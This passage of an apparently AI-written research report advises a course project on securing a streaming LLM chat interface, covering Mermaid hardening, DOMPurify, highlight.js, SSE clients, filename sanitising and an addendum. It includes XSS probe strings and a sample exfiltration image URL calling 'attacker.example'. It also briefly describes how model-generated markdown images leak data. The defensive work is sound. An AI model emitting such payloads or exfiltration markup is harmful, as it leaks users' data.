`MEASURED` (mermaid 12.4.1):
- Signature is `await mermaid.parse(text, {suppressErrors: true})` — **it is async, returns a Promise.**
- With `suppressErrors: true` it **returns `false`** on invalid input instead of throwing. Without it, it throws `UnknownDiagramError`.
- On success it resolves to **`{ diagramType, config }`** — where `config` is *the config the diagram tried to set*. **That is a free injection detector**, and it is the cleanest validation gate available:
  ```js
  const r = await mermaid.parse(text, { suppressErrors: true });
  if (!r) return renderAsCodeBlock(text);                 // not a valid diagram
  if (Object.keys(r.config ?? {}).length) return renderAsCodeBlock(text); // tried to set config → reject
  ```
- **It does not execute anything** — no alert fired, no DOM written. **But it is not side-effect-free**: calling `parse()` on a diagram with a directive **mutates the global mermaid config** (I watched `htmlLabels` flip from `false` to `true`). The good news is it does not leak into the *next* parse — a subsequent benign parse read `false` again. Still, **call `mermaid.initialize()` before every render**, not once at startup.

### 4.6 Server-side rendering with `mermaid-cli` — non-starter

`DERIVED`, and I am declaring the gap: **I could not obtain reliable published figures for `@mermaid-js/mermaid-cli` render time or memory per diagram.** The delegated agent researching this did not return before I finished. What is not in dispute is that `mermaid-cli` drives **Puppeteer + a full headless Chromium**. On a 4 vCPU Fargate task that is already CPU-starved running a 2B model at 5 tok/s, adding a Chromium process per diagram will contend directly with llama.cpp's threads and degrade the one number your demo is judged on. Do not do it. Client-side rendering is also *free* for you — the user's machine is idle while it waits for tokens.

### 4.7 The Mermaid block, end to end

```js
import DOMPurify from 'dompurify';
let mermaid; // lazily imported — see §6 for why

const MERMAID_CFG = {
  startOnLoad: false,
  securityLevel: 'strict',
  htmlLabels: false,
  flowchart: { htmlLabels: false },
  // THE load-bearing line: stops %%{init}%% AND YAML front matter from
  // re-enabling HTML labels, which is what renders remote <img>.
  secure: ['secure', 'securityLevel', 'htmlLabels', 'startOnLoad',
           'maxTextSize', 'suppressErrorRendering', 'maxEdges'],
  maxTextSize: 50000,
  maxEdges: 200,
};

export async function renderMermaid(code, id) {
  if (!mermaid) mermaid = (await import('mermaid')).default;  // ~190-222 KB gzip, once
  mermaid.initialize(MERMAID_CFG);                            // re-init every time: parse() mutates config

  const parsed = await mermaid.parse(code, { suppressErrors: true });
  if (!parsed) return null;                                   // not a diagram → fall back to a code block
  if (Object.keys(parsed.config ?? {}).length) return null;   // tried to inject config → refuse

  const { svg } = await mermaid.render(id, code);

  // CVE-2026-23630's actual defect was skipping this step.
  return DOMPurify.sanitize(svg, {
    USE_PROFILES: { svg: true, svgFilters: true, html: true },
    FORBID_TAGS: ['script', 'foreignObject', 'style'],
    FORBID_ATTR: ['onload', 'onerror', 'onclick', 'style'],
  });
}
```
`DERIVED` (assembled from the measurements above). Two notes: forbidding `foreignObject` is belt-and-braces on top of `htmlLabels:false` — it is the element that carries HTML labels. And wrap the `render` call in a timeout given the three DoS CVEs.

---

## 5. Syntax highlighting

### 5.1 Sizes — measured, bundled with esbuild, minified, gzipped

`MEASURED` (`esbuild --bundle --minify --format=esm`, then `gzip -9`):

| Build | Minified | **Gzip** |
|---|---|---|
| `highlight.js` core + 8 languages (js, ts, python, bash, json, yaml, sql, xml) | 53,073 B | **17.2 KB** |
| `highlight.js` **all** languages (`lib/index.js`) | 1,089,603 B | **313 KB** |
| **Whole stack**: `marked` + `remend` + `DOMPurify` + hljs(8 langs) | 170,851 B | **57.3 KB** |

highlight.js **11.12.0**, published 2026-08-12, BSD-3-Clause, zero deps. `SOURCE`

**Never import `highlight.js` wholesale** — 313 KB gzip for languages a 2B model will rarely emit. Register 8–10 explicitly. `DERIVED`

Shiki **4.6.1** (2026-12-07, MIT) produces better output but ships TextMate grammars + an Oniguruma WASM engine; it is substantially heavier for a budget-constrained SPA and I did not measure a realistic Shiki bundle — **declared gap**. Prism **1.30.0** (2025-03-10) with a `2.0.0-alpha.1` from 2026-09-08 — a stable release that is 21 months old with an unlanded v2 is a maintenance smell. `SOURCE`+`DERIVED`. **Recommendation: highlight.js, 8 languages.**

### 5.2 Is a highlighter an XSS vector on untrusted input? No — highlight.js escapes

`MEASURED` (hljs 11.12.0), probes and results:

| Input | Escaped? |
|---|---|
| `var x = "<img src=x onerror=alert(1)>";` (js) | yes — `&lt;img …&gt;` |
| `</script><img src=x onerror=alert(1)>` (js) | yes |
| `<img src=x onerror=alert(1)>` (**xml**, the worst case) | yes — `&lt;<span…>img</span> …&gt;` |
| `` const a = `</code></pre><img …>`; `` | yes |

No probe produced a live tag. The caveat `DERIVED`: this covers `hljs.highlight(code, {language})` with a **validated** language name — take the fence info-string from the model and check it against your registered-language list, don't pass it through.

### 5.3 Does sanitising after highlighting break it? Only if you forget `class`

`MEASURED`:
- With `span` in `ALLOWED_TAGS` and **`class` in `ALLOWED_ATTR`**, DOMPurify output is identical to the input apart from `&quot;` → `"` (harmless re-serialisation normalisation). Highlighting fully preserved.
- With `class` **omitted**: `<span class="hljs-keyword">function</span>` → `<span>function</span>`. The markup survives, **all colour silently disappears**, and nothing errors.

That silent-failure mode is the single most likely way this breaks in your build. It is why `class` is in the §2.3 config with a comment.

---

## 6. The SSE client side

### 6.1 `EventSource` vs `fetch` + `ReadableStream`

**`EventSource` cannot set headers. Confirmed from the spec.** `SOURCE` (WHATWG HTML, Server-sent events): the constructor is `EventSource(url, optional EventSourceInit = {})` and **`EventSourceInit` has exactly one member, `withCredentials`** (default `false`). The only headers the UA sets are `Accept` and `Last-Event-ID`. There is no mechanism for `Authorization`.

**Consequence** `DERIVED`: with a bearer token you have three options — put the token in the query string (it then lands in ALB access logs and browser history: **don't**), switch to a cookie (`withCredentials: true`, and then you own CSRF), or **use `fetch` + `ReadableStream`**. Use `fetch`.

Other spec facts worth knowing `SOURCE`:
- Non-200 status or a Content-Type other than `text/event-stream` → the connection **fails permanently**, `error` fires, **no reconnect**.
- On a clean body end (not a network error) `EventSource` **reconnects automatically** after the reconnection time (implementation-defined, "a few seconds", settable by a `retry:` field). For a chat completion that means **it will silently re-issue your generation request** — an expensive and confusing default on a model that takes 30 s per answer. Another reason to use `fetch`.

### 6.2 The client

```js
const controller = new AbortController();

const res = await fetch('/api/chat', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
  body: JSON.stringify({ messages }),
  signal: controller.signal,
});
if (!res.ok || !res.body) throw new Error(`stream failed: ${res.status}`);

const reader = res.body.pipeThrough(new TextDecoderStream()).getReader();
let sseBuf = '', content = '', lastEvent = Date.now();

// dead-stream detection: the server must send a heartbeat; we watch for silence.
const watchdog = setInterval(() => {
  if (Date.now() - lastEvent > 30_000) { controller.abort(); clearInterval(watchdog); }
}, 5_000);

try {
  while (true) {
    const { value, done } = await reader.read();
    if (done) break;
    lastEvent = Date.now();
    sseBuf += value;
    // SSE frames are separated by a BLANK LINE, not by newline. Handle \r\n\r\n too.
    let i;
    while ((i = sseBuf.search(/\r?\n\r?\n/)) !== -1) {
      const frame = sseBuf.slice(0, i);
      sseBuf = sseBuf.slice(i + frame.match(/\r?\n\r?\n$/)?.[0].length || i + 2);
      for (const line of frame.split(/\r?\n/)) {
        if (line.startsWith(':')) continue;             // heartbeat comment
        if (!line.startsWith('data:')) continue;
        const data = line.slice(5).trimStart();
        if (data === '[DONE]') { controller.abort(); break; }
        content += JSON.parse(data).delta ?? '';
        scheduleRepaint();                               // see §7
      }
    }
  }
} finally {
  clearInterval(watchdog);
  reader.cancel().catch(() => {});
}
```

**The stop button must really abort** `DERIVED`: `controller.abort()` destroys the underlying HTTP stream, which propagates ALB → FastAPI → `llama-server`, which releases the slot. Merely hiding the output or `break`ing out of the read loop without cancelling leaves the TCP connection open and **the llama.cpp slot occupied** — with 4 concurrent users and 4 slots, three abandoned streams make your demo look dead. Also call `reader.cancel()` in a `finally`.

### 6.3 Buffering between `llama-server` and the browser

Honest status `DERIVED` + `COMMUNITY`:
- **`X-Accel-Buffering: no` is an nginx directive.** It is meaningful only if an nginx (or an ingress built on it) is in the path. You have ALB → Fargate, so **it is almost certainly a no-op for you** — harmless to send, but do not treat it as the fix. Cargo-culting it is exactly the sort of thing your brief asks me to call out.
- **ALB response buffering: disputed, could not confirm from AWS primary docs.** I attempted the AWS ELB documentation page and it did not render its content to a fetch. Community sources contradict each other — one tutorial claims ALB buffers, a developer article says SSE works through ALB out of the box and blames CDNs instead. **No reliable figure found.** The 60-second default idle timeout is widely and consistently reported (configurable upward), but I could not confirm it against AWS's own docs in this session either.
- **The real risk for you is prefill, not generation** `DERIVED`. Once tokens flow at 5/s the connection is never idle. But **time-to-first-token** on a CPU-bound 2B model with a long prompt can plausibly exceed 60 s, and that *is* idle time. **Mitigation: have FastAPI emit an SSE comment heartbeat (`: ping\n\n`) immediately on connect and every ~15 s until the first real token.** That defeats any idle timeout anywhere in the path and gives you a free liveness signal for the watchdog above. Do this regardless of how the ALB question resolves — it is cheap and it is the thing that would otherwise fail live on stage.
- Set `Content-Type: text/event-stream`, `Cache-Control: no-cache`, `Connection: keep-alive`, and do not set `Content-Length`.

---

## 7. Rendering at 5 tok/s specifically

`DERIVED` throughout, anchored on the §1.3 measurement.

**Repaint cadence.** At 5 tok/s, per-token repainting *is* 5 fps — there is no flood to throttle. But do not paint from the network callback: coalesce into a `requestAnimationFrame`.
```js
let pending = false;
function scheduleRepaint() {
  if (pending) return;
  pending = true;
  requestAnimationFrame(() => { pending = false; repaint(); });
}
```
This costs nothing (1.3 ms/frame), naturally collapses bursts, and pauses in background tabs. **Do not add a 100 ms timer** — it adds latency to the one thing the user is watching, and at 5 tok/s you cannot afford to look slower than you are.

**Typing indicator: yes, and it is the highest-value small thing you can build.** A blinking block cursor appended to the last text node makes a 5 tok/s stream read as "deliberate" instead of "broken". Implement it as a CSS `::after` on the last element, not a DOM node — if it is a real node, `morphdom` has to move it every frame. Also show a distinct "thinking" state during prefill, when *no* tokens are arriving: that silence is the worst part of the UX and an un-narrated 20 s gap is what makes a demo look hung.

**Scrolling: stick-to-bottom, but release on user intent.** Track whether the user is within ~50 px of the bottom; auto-scroll only then. Any upward wheel/touch/keyboard scroll sets `following = false` until they return to the bottom. Fighting the user's scroll is the single most-complained-about behaviour in streaming chat UIs. Use `scrollTop = scrollHeight` (instant), not `smooth` — at 5 fps, smooth scrolling animations overlap each other and visibly judder.

**Accessibility — the live region will flood.** `aria-live="polite"` on a container that mutates 5×/s makes most screen readers either re-announce the whole buffer or queue announcements until long after the stream ends. Either way it is unusable.
- Do **not** put `aria-live` on the streaming element.
- Mark the streaming container `aria-busy="true"` while generating.
- When the stream completes, set `aria-busy="false"` and announce **once** into a separate visually-hidden `aria-live="polite"` region — either the full response or "Response complete, N words".
- Give the stop button a real `<button>` with an accessible name, and move focus sensibly when generation ends.

---

## 8. File download of generated content

```js
function downloadText(filename, text, mime = 'text/plain') {
  const blob = new Blob([text], { type: mime });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = safeFilename(filename);
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 0);   // or you leak the blob for the page's lifetime
}
```

**The model-chosen filename is untrusted.** `DERIVED`, with spec backing `SOURCE` (WHATWG HTML, "Downloading resources"): the spec says the `download` value is a *recommendation* that the UA "should" adjust to suit the filesystem, and that UAs "should ignore any directory or path information" from the attribute. It also permits UAs to append a known-safe extension for dangerous types. **But these are `should`s, not guarantees, and the spec text does not address RTL-override characters or double extensions.** Sanitise yourself:

```js
function safeFilename(name, fallback = 'download.txt') {
  if (typeof name !== 'string') return fallback;
  let n = name
    .normalize('NFC')
    .replace(/[‪-‮⁦-⁩‎‏]/g, '') // RTL/LTR override + isolates
    .replace(/[\u0000-\u001F\u007F]/g, '')                    // control chars
    .replace(/[\\/]/g, '_')                                   // path separators
    .replace(/^\.+/, '')                                      // leading dots, ../ and hidden files
    .replace(/[<>:"|?*]/g, '_')                               // Windows-illegal
    .trim()
    .slice(0, 100);
  if (/^(CON|PRN|AUX|NUL|COM[1-9]|LPT[1-9])(\.|$)/i.test(n)) n = '_' + n;  // Windows reserved
  // collapse double extensions: invoice.pdf.exe -> invoice_pdf.exe is wrong;
  // instead force YOUR extension for the content type you actually generated.
  const base = n.replace(/\.[^.]*$/, '') || 'download';
  return `${base}.txt`;   // or .md / .json — chosen by you, never by the model
}
```
`DERIVED`. The strongest control is the last line: **you know what you generated, so you choose the extension.** Never let the model pick it. The RTL-override trick (`report‮gnp.exe` displaying as `reportexe.png`) is defeated by stripping those code points. And since the content came from your own origin via a `blob:` URL there is no cross-origin `Content-Disposition` question.

---

## 9. Peer-vote impact — three things, concretely

`DERIVED`, opinionated as requested.

1. **Narrate the wait, then make the cursor feel alive.** Your model's defining characteristic is that it is slow. Hiding that reads as broken; *pacing* it reads as considered. Build: a distinct prefill state ("reading your question…") with a real indeterminate indicator, then a blinking block cursor that rides the last character during generation, then a clean removal with a subtle fade on the final token. This is maybe 40 lines of CSS and JS and it is worth more votes than any other single thing here, because every voter will watch it for 30 seconds.

2. **Put the tok/s counter and slot occupancy on screen.** A small live readout — `5.2 tok/s · slot 2/4 · 18.4 s` — turns your biggest weakness into the most interesting thing in the room. It says "I measured this system" rather than "my demo is slow." In a Build→Break→Defend course this is also free credibility with the grader, and it costs you a `<span>` you already have the numbers for.

3. **Make the code block and the diagram look finished.** A copy button that confirms ("Copied ✓"), a language label in the corner of each fence, and Mermaid diagrams that theme with the page rather than arriving in default Mermaid grey. These are the two elements a 2B model emits most often and they are what people screenshot. Combined with the blocked-image placeholder from §3.3 — which, styled well, looks *deliberate and secure* rather than broken — this is the difference between "a student project" and "a product".

What **not** to spend time on: a model picker, a settings panel, conversation history sidebars, or markdown tables. None of it will be exercised in a 5-minute demo.

---

## 10. Ranked build list

Protection × impact ÷ hours. `DERIVED`

| # | Task | Hours | Why it ranks here |
|---|---|---|---|
| 1 | **Drop `img` from `ALLOWED_TAGS`** + the §2.3 DOMPurify config | 0.5 | Closes the headline exfiltration class outright. Highest ratio in the project. |
| 2 | **CSP header in FastAPI middleware** (§3.4) | 0.5 | Measured to block the remote image; also the only control covering Mermaid's `<img>`. |
| 3 | **Mermaid config: `htmlLabels:false` + `secure:[…,'htmlLabels']` + sanitise the SVG** | 1 | Closes the second exfil channel and the actual CVE-2026-23630 defect. Replaces all regex-stripping. |
| 4 | **`remend` + fence healing** | 1 | Fixes rendering flicker *and* the mid-stream live-`<img>` window from §2.7. |
| 5 | **`fetch` + `ReadableStream` + `AbortController`** (not `EventSource`) | 1.5 | Required for bearer auth; stop button actually frees the llama.cpp slot. |
| 6 | **`morphdom` instead of `innerHTML`** | 1 | Restores text selection, scroll anchoring, animations. 3.1 KB. |
| 7 | **SSE heartbeat during prefill** (server side, 10 lines) | 0.5 | Prevents the idle-timeout failure that would otherwise bite live on stage. |
| 8 | **Prefill state + typing cursor + stick-to-bottom-with-release** | 2 | The peer-vote item. |
| 9 | **`highlight.js` core + 8 languages, `class` in `ALLOWED_ATTR`** | 1 | 17.2 KB; silent-failure trap documented. |
| 10 | **Lazy `await import('mermaid')`** | 0.5 | Keeps you inside the 1 MB budget — the UMD build alone is 1.66 MB gzip. |
| 11 | **Click-to-load placeholder with hostname** (§3.3) | 2 | Turns a security "no" into a visible feature. Below the line only because #1 already delivers the protection. |
| 12 | **`aria-busy` + single completion announcement** | 1 | Cheap, and the alternative (`aria-live` at 5 Hz) is actively worse than nothing. |
| 13 | **Filename sanitiser + fixed extension** | 0.5 | Small surface, small cost. |
| 14 | **Mermaid render timeout** | 0.5 | Three DoS CVEs in 2026; a classmate will try one. |

### "We know this doesn't work" — the defend-slide list

| Non-control | Why it fails |
|---|---|
| **DOMPurify with a permissive config** | DOMPurify's *default* config allows `<img src="https://…">`, allows `data:` URIs on `<img>`, and keeps the `style` attribute — all three verified locally. Remote-resource loading is an **explicit Non-Goal** of the library. A permissive DOMPurify does not address exfiltration at all. |
| **An `img-src` allowlist containing any third-party host** | Your brief's own finding: 19 products, every allowlist bypassed — expired domain, open redirect, the vendor's own image proxy. `img-src 'self'` or nothing. |
| **Regex-stripping `<script>`** | Defeated by `<scr<script>ipt>`, by attribute-context breakouts, and by `onerror=` on any tag. It never touches the exfiltration path, which uses no script at all. |
| **Escaping instead of sanitising** | Escaping the whole buffer kills markdown rendering, which is the feature. Escaping selectively re-creates the parser-differential bug you were avoiding. |
| **Regex-stripping `%%{init}%%` from Mermaid** | Mermaid's own regex is case-insensitive, allows internal whitespace, allows multiline bodies, makes the closing `}%%` **optional**, and is unanchored. And it misses **YAML front matter** entirely, which I measured overriding `htmlLabels`. Use the `secure` config key. |
| **`securityLevel:'strict'` as the Mermaid answer** | Measured: strict blocks script execution but **not** remote image loads. A default-config strict Mermaid still exfiltrates. |
| **Sanitising each SSE chunk** | Measured: `["<im","g src=x onerr","or=alert(1)>"]` sanitised per chunk and concatenated produces garbage and no guarantee. Sanitise the whole buffer. |
| **Testing only the completed response** | Measured: exactly one stream prefix emits a live remote `<img>` that the finished document renders inertly. Final-output tests cannot see it. |
| **`X-Accel-Buffering: no` as the SSE fix** | An nginx directive. There is no nginx in ALB → Fargate. Harmless, but it is not the control; a server-side heartbeat is. |
| **`EventSource` with a bearer token** | Spec-confirmed impossible. `EventSourceInit` has one member. |
| **`aria-live="polite"` on the streaming element** | Floods or stalls every major screen reader at 5 updates/s. |
| **`SAFE_FOR_TEMPLATES` "for extra safety"** | You have no client-side template engine. It protects nothing here and is the most bypass-prone flag in DOMPurify. |
| **Server-side Mermaid via `mermaid-cli`** | Puppeteer + headless Chromium contending with llama.cpp on 4 vCPU. The client is idle; render there. |

---

## Declared gaps and failures

1. **`@mermaid-js/mermaid-cli` render time and memory — no reliable figure found.** The sub-agent tasked with it had not returned when I completed. My "non-starter" verdict is `DERIVED` from the Puppeteer/Chromium requirement and your CPU constraint, **not** from measured figures.
2. **ALB response buffering — could not confirm from AWS primary sources.** The AWS ELB docs page did not render to a fetch. Community sources actively contradict each other. The 60 s default idle timeout is widely reported but I did not confirm it against AWS's own documentation either. My heartbeat recommendation is robust to either answer, which is why I made it unconditional.
3. **The 2026 DOMPurify CVE table in §2.6 is `DELEGATED`.** I verified DOMPurify 3.5.1's *behaviour* extensively myself, and independently confirmed the version and publication date, but I did **not** verify each of the ~20 individual 2026 CVE identifiers. Treat the specific IDs as needing a check before you cite them in a graded document. The structural conclusion (the clusters are `IN_PLACE`, `SAFE_FOR_TEMPLATES`, and config-widening; none affect the recommended config) is the part I would stand behind.
4. **One disagreement with the delegated research, resolved in favour of my own measurement.** It reported that "both the `<style>` element and the `style` attribute are allowed by default". I measured that the **attribute** survives (confirmed) but the **element** is dropped in fragment context and only survives under `WHOLE_DOCUMENT`. The security conclusion is unchanged — the attribute is the exfiltration channel — but the detail differs.
5. **Shiki bundle size not measured.** I measured highlight.js and reported Prism's metadata, but did not build a realistic Shiki bundle. If you want Shiki, measure it before committing.
6. **`micromark`, `markdown-it`, `react-markdown`, `streamdown` bundle sizes not measured** — only their dependency counts, licences and release dates, which were enough to rank them out.
7. **mXSS testing was done in jsdom, not a real browser parser.** cure53 themselves note that a clean jsdom result is *necessary but not sufficient* — jsdom's parser is not a browser parser, and the parser-differential bug classes need Chromium/Firefox/WebKit to confirm. My DOMPurify probes should be re-run in a real browser before you make strong claims about them. (My Mermaid and CSP results **were** obtained in real headless Chrome.)
8. **I could not verify `securityLevel` override behaviour on the mermaid version Docmost shipped.** The Docmost advisory says directives "allow overriding securityLevel"; on mermaid 12.4.1 I measured that they cannot. Either Docmost pinned an older mermaid or the advisory text is loose. I did not chase it down, because the actionable finding — *sanitise Mermaid's output before inserting it* — holds either way.
9. **A port collision briefly contaminated one measurement.** An early Mermaid browser probe on port 8731 returned results from a different page — a sub-agent had bound the same port. I detected the mismatch, discarded those numbers, and re-ran every Mermaid measurement on a dedicated port. **No contaminated figure appears in this report**, but I am flagging it because it is exactly the kind of thing that silently produces a confident wrong number.
10. **Claims I accepted from your brief without re-deriving**, per your instruction: the 19-product breach history, the GitHub-stopped-rendering-images outcome, and the framing that the markdown renderer is the highest-risk feature. I did independently confirm the OWASP LLM10:2026 Prevention #9 text.

---

### Housekeeping

No files were written into the project. All work is in the session scratchpad at `/private/tmp/claude-501/-Users-yashdeep94-Documents-Northeastern-University-Courses/ddf52470-df19-4375-beb0-770252cae04d/scratchpad/`, which is ephemeral. Test servers and browser profiles created during measurement were shut down and removed.

One sub-agent (Mermaid CVE research) had not returned when I finished; its findings on `mermaid-cli` SSR are gap #1 above. Everything else it was asked for, I obtained from primary sources myself — OSV for the CVEs, mermaid's shipped source for the directive regex and `secure` list, and real Chrome for the behavioural results.
---

# ADDENDUM — 2026-12-09, after delivery

The Mermaid research listed as **declared gap #1** returned after the report above was written. It
**closes that gap**, **independently corroborates four measurements**, and **reverses one
recommendation**.

## A1. Four findings were independently reproduced — the highest-confidence items in this file

Found twice, by different methods and different artefacts:

| Finding | Method 1 | Method 2 |
|---|---|---|
| **CVE-2026-23630 is a Docmost CVE, not Mermaid** (0.3.0–0.23.2 → 0.24.0) | OSV API | NVD REST API + GHSA-r4hj-mc62-jmwj |
| **`securityLevel` cannot be set from inside a diagram** — it is on mermaid's `secure` key list | read shipped `dist` + 7 variants in headless Chrome | read `config.schema.yaml` + `config.ts` at tag `mermaid@12.4.1`, tested on 11.11.0 and 12.4.1 via Playwright |
| **`mermaid.parse()` mutates global config as a side effect** | `htmlLabels` flipped `false`→`true` | theme/logLevel leak, traced to `processAndSetConfigs()` → `configApi.addDirective()` |
| **The directive regex surface** (case-insensitive, any line, any indent, multiline, **optional terminator**) | — | two independent reads of two artefacts agreeing byte-for-byte |

## A2. ✅ Gap #1 closed — `mermaid-cli` SSR is a confirmed non-starter, and **no figures exist**

The original "no reliable figure found" was right, and is now **positively established**:

- `@mermaid-js/mermaid-cli` 12.2.0 (2026-11-02) bundles mermaid `^12.2.0`, `engines node >=22.13.0`,
  and `peerDependencies {puppeteer ^25.0.0}` with **no `peerDependenciesMeta`** — the peer is **not
  optional**, so npm 7+ installs it and triggers puppeteer's postinstall Chromium download. `SOURCE`
- **No batch mode, no server mode.** Each `mmdc` launches and closes its own Chromium. `-j/--jobs`
  applies only to multi-block Markdown input. `SOURCE` (`src/index.js`)
- Maintainer `aloisklink` on record: *"The slow part about mermaid-cli is that every time you run it,
  it creates a new puppeteer browser… If you just create this browser once, it will greatly speed up
  your process."* And on `--jobs`: *"browser pages are quite CPU and RAM intensive."* `COMMUNITY`
- **No official per-render time, RSS or CPU figure exists**; zero OOM reports on the tracker.

> 🚨 **Two third-party numbers are circulating. Do not cite either.** (~1.9–2.3 s / ~300 MB, from a
> *competing Rust reimplementation*; and "3 s → 200 ms", from a personal blog.) **No run counts, no
> hardware, no methodology, and both test 11.x.**

**Verdict unchanged, now evidence-backed.** The only SSR shape worth costing is a **long-lived
Chromium** via the Node export `renderMermaid(browser, definition, outputFormat, opts)` — and the
README states *"the NodeJS API is not covered by semver."* **Keep rendering client-side.**

## A3. ❌ RECOMMENDATION REVERSED — do not build on `securityLevel:'sandbox'`

§4.4 offered `sandbox` as the fallback if you cannot afford `style-src 'unsafe-inline'`.
**That is now a bad bet: it is being removed in v13.**

- The public repo `mermaid-js/mermaid-v13` exists (created 2026-10-31, last push 2026-12-03). Its
  migration doc reportedly says legacy `antiscript` and `sandbox` *"resolve to strict with a
  SECURITY_LEVEL warning; there is no sandbox iframe mode"*, with issue `mermaid-v13#1242` recording
  the maintainer decision (2026-12-01) to keep only `loose`/`strict`/`stricter`.
  ⚠️ **Relay-grade quotation** — treat the **direction** as reliable, the **wording** as unverified.
- **Five multi-year-open sandbox defects, all still open:** `#4289` iframe height ignores SVG scaling ·
  `#5034` dark-theme background stays white · `#4955` host CSS/icon fonts don't cross the boundary ·
  `#4985` gitGraph doesn't render at all under sandbox · `#4694` first diagram fails under sandbox in Firefox.
- **Relative links are broken under sandbox** (a `data:` URI has no base URL). Two PRs propose a
  `sandboxBaseUrl` config; **neither key exists in 12.4.1.**

> ✅ **Revised:** use **`strict` + `htmlLabels:false` + the `secure` list + sanitise the SVG** (exactly
> §4.7) and **accept `style-src 'unsafe-inline'` for the diagram path** — or render diagrams into an
> iframe **you** control. **Do not architect around mermaid's sandbox.** §4.7 never depended on it, so
> it stands unchanged.

## A4. New material to fold into the build

- 📌 **Pin `"12.4.1"` EXACTLY, not `^12.4.1`.** The caret silently carries you into a future 12.x with
  a new DoS. And **12.4.1's sole change is** *"Prevent state, flowchart, ER and class diagrams from
  hanging when a container is nested inside itself"* — **a hang on malformed input, which is exactly
  what a 2B model emits by accident.** A concrete reason to prefer it over 12.4.0. `SOURCE`
- **Transitive KaTeX reason to be on 12.x at all:** CVE-2026-103923 (KaTeX prototype pollution,
  affects `>=0.11.0 <0.18.2`, fixed 0.18.2). Mermaid pinned `katex ^0.16.47` through 12.1.0 and moved
  to `^0.18.0` at 12.2.0. **So 12.2.0+ clears it; 11.x does not.** A clean `mermaid@12.4.1` install
  audits 0 vulns and resolves katex 0.18.10.
- `%%{wrap}%%` is a **real separate directive type**, not just a sequence sub-key as the docs imply —
  `preprocess.ts` calls `detectDirective(code, 'wrap')` explicitly. **Widens the surface further.**
- ⭐ **Don't hand-roll the stripper — import mermaid's own:** `removeDirectives` from
  `mermaid/dist/utils.js`, plus `matchFrontMatter` and `stripAnyComments` from
  `mermaid/dist/diagram-api/regexes.js`. You then **track upstream automatically.**
  🚨 **Hazard worth a slide:** mermaid's source documents that its own `frontMatterRegex` and
  `anyCommentRegex` **backtrack quadratically** (**256 ms and 339 ms** on inputs inside the default
  50k `maxTextSize`), which is why it ships linear-time scanners instead. **A hand-written regex
  stripper over untrusted LLM text inherits that ReDoS.**
- 🚨 **`parse()` is WHERE a hang would happen, not a shield against one.** It runs `addDiagrams()` and
  the full `Diagram.fromText()`, so grammar and DB population execute. **The §4.7 gate does not
  insulate you from the Gantt/XY/radar DoS CVEs — it is the call site where they would fire.**
  **Put the timeout around `parse()` too, not just `render()`.**
- ⚖️ **Nuance on `'loose'`, worth knowing so a grader cannot pick it apart:** `sanitizeText()` runs
  DOMPurify in **every** mode including `loose`, so loose is **not** a naked `innerHTML`. The real
  difference is that it enables click handlers and skips an extra escaping pass. **Do not overstate
  loose as "guaranteed XSS."**
- **Docmost's actual fix was `${err}` → `${DOMPurify.sanitize(err)}`** — a +2/−1 one-file change on the
  **error-message** path. Persuasive inference: the real vector was a **parse-error message echoing
  attacker HTML** into a `dangerouslySetInnerHTML` string, and **the `%%{init}%%` narrative in that
  advisory is probably misattributed root cause.** Either way the lesson holds: **sanitise Mermaid's
  output before inserting it.**

## A5. ⚖️ Where the two passes disagree — and why §4 stands

The sub-agent concluded the directive channel is a non-issue, because `securityLevel` holds and
`htmlLabels` alone *"does not produce XSS, because `sanitizeText()` still runs DOMPurify."*

> **That is correct about XSS and incomplete about the actual threat.** The headline Mermaid finding
> here is **exfiltration, not script execution.** Measured in real Chrome: `htmlLabels:true` —
> reachable via directive **or** YAML front matter — makes a node label render a **live remote
> `<img src="https://attacker.example/x.png?d=SECRET">`** inside a `foreignObject`. **DOMPurify does
> not strip a legitimate remote image, so `sanitizeText()` running is not a defence. No alert fires;
> the data still leaves.** **Keep `htmlLabels` on the `secure` list.**
>
> Its own data supports this indirectly: **four 2026 CSS-injection CVEs**, including **CVE-2026-50159
> where injected CSS escapes to *sibling* elements of the diagram** — and `url()` is the same
> exfiltration primitive. **That is also why `style-src 'unsafe-inline'` for the Mermaid path is a
> real cost, not a formality.**

## A6. Declared gaps — revised

- **Gap #1 (mermaid-cli figures): CLOSED**, in the sense that it is now established that **no reliable
  public figure exists.** The architectural verdict is `DERIVED`, not measured.
- **NEW:** the **v13 sandbox-removal wording is relay-grade.** Repo existence independently verified;
  the quoted migration text was not. **Re-read `MIGRATION.md` in `mermaid-js/mermaid-v13` before
  quoting it in a graded document.**
- **NEW:** **which mermaid version first added `securityLevel` to the `secure` allowlist is unknown.**
  Confirmed present at 11.10.0 and 12.4.1; pre-v11 file layout differs and tag greps found nothing.
  **Do not write a "since version X" claim.**
- **NEW / CORRECTION:** whether sandbox breaks **text selection, copy, printing or accessibility** —
  **no reports found either way, and neither pass tested it.** §4.4 asserted selection/copy breakage
  on the basis that `contentDocument` is `null` across the opaque origin. **That inference is sound
  for *programmatic* access, but user-driven selection was not tested.** Soften that line to
  *"cannot be read programmatically; user-level selection untested."*
- Gaps 3–10 of the original report are unchanged.
